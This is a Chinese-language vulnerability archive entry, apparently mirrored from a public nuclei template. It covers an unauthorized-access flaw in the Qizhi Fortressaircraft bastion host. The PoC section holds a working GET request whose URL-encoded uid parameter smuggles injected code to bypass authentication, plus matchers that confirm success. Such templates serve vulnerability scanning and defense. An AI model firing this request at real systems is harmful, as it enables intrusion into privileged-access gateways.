---
title: 'qizhi-fortressaircraft-unauth: Qizhi Fortressaircraft Unauthorized Access'
cve: ''
severity: 高危
type: ''
vendor: ''
product: qizhi fortressaircraft
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qizhi-fortressaircraft-unauth.yaml
biupoc_url: https://poc.biu.life/ti/D0KYclZayPNfgrF3jmGcCGW7XYnvJq6eIFsH3qn-H10gMAtx2flKMHZAjkAPtlqVT1QQVzbIVwTRAk1pdMn-4fuRJ8XfzBm_uh_Povs
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qizhi-fortressaircraft-unauth.yaml
---

# qizhi-fortressaircraft-unauth: Qizhi Fortressaircraft Unauthorized Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D0KYclZayPNfgrF3jmGcCGW7XYnvJq6eIFsH3qn-H10gMAtx2flKMHZAjkAPtlqVT1QQVzbIVwTRAk1pdMn-4fuRJ8XfzBm_uh_Povs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：qizhi fortressaircraft
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Qizhi Fortressaircraft is vulnerable to Unauthorized Access.

## PoC

```yaml
id: qizhi-fortressaircraft-unauth

info:
  name: Qizhi Fortressaircraft Unauthorized Access
  author: ritikchaddha
  severity: high
  description: Qizhi Fortressaircraft is vulnerable to Unauthorized Access.
  reference:
    - https://mp.weixin.qq.com/s/FjMRJfCqmXfwPzGYq5Vhkw
  metadata:
    max-request: 1
  tags: qizhi,fortressaircraft,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/audit/gui_detail_view.php?token=1&id=%5C&uid=%2Cchr(97))%20or%201:%20print%20chr(121)%2bchr(101)%2bchr(115)%0d%0a%23&login=shterm"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "错误的id"
          - "审计管理员"
          - "事件审计"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e9a37616714dcc1cb4a209ed8ac8e03c6634f7245a16ff536f0e2bab27f3f4c6022100e0820dd6f4c9f40ed692c6025acb1ffc9da4318e02d543f5dfdadf0ac4fc8c2c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_qizhi-fortressaircraft-unauth-qizhi-fortressaircraft-unauthorized-access.yaml`](../../pocs/2025/2025_qizhi-fortressaircraft-unauth-qizhi-fortressaircraft-unauthorized-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qizhi-fortressaircraft-unauth.yaml
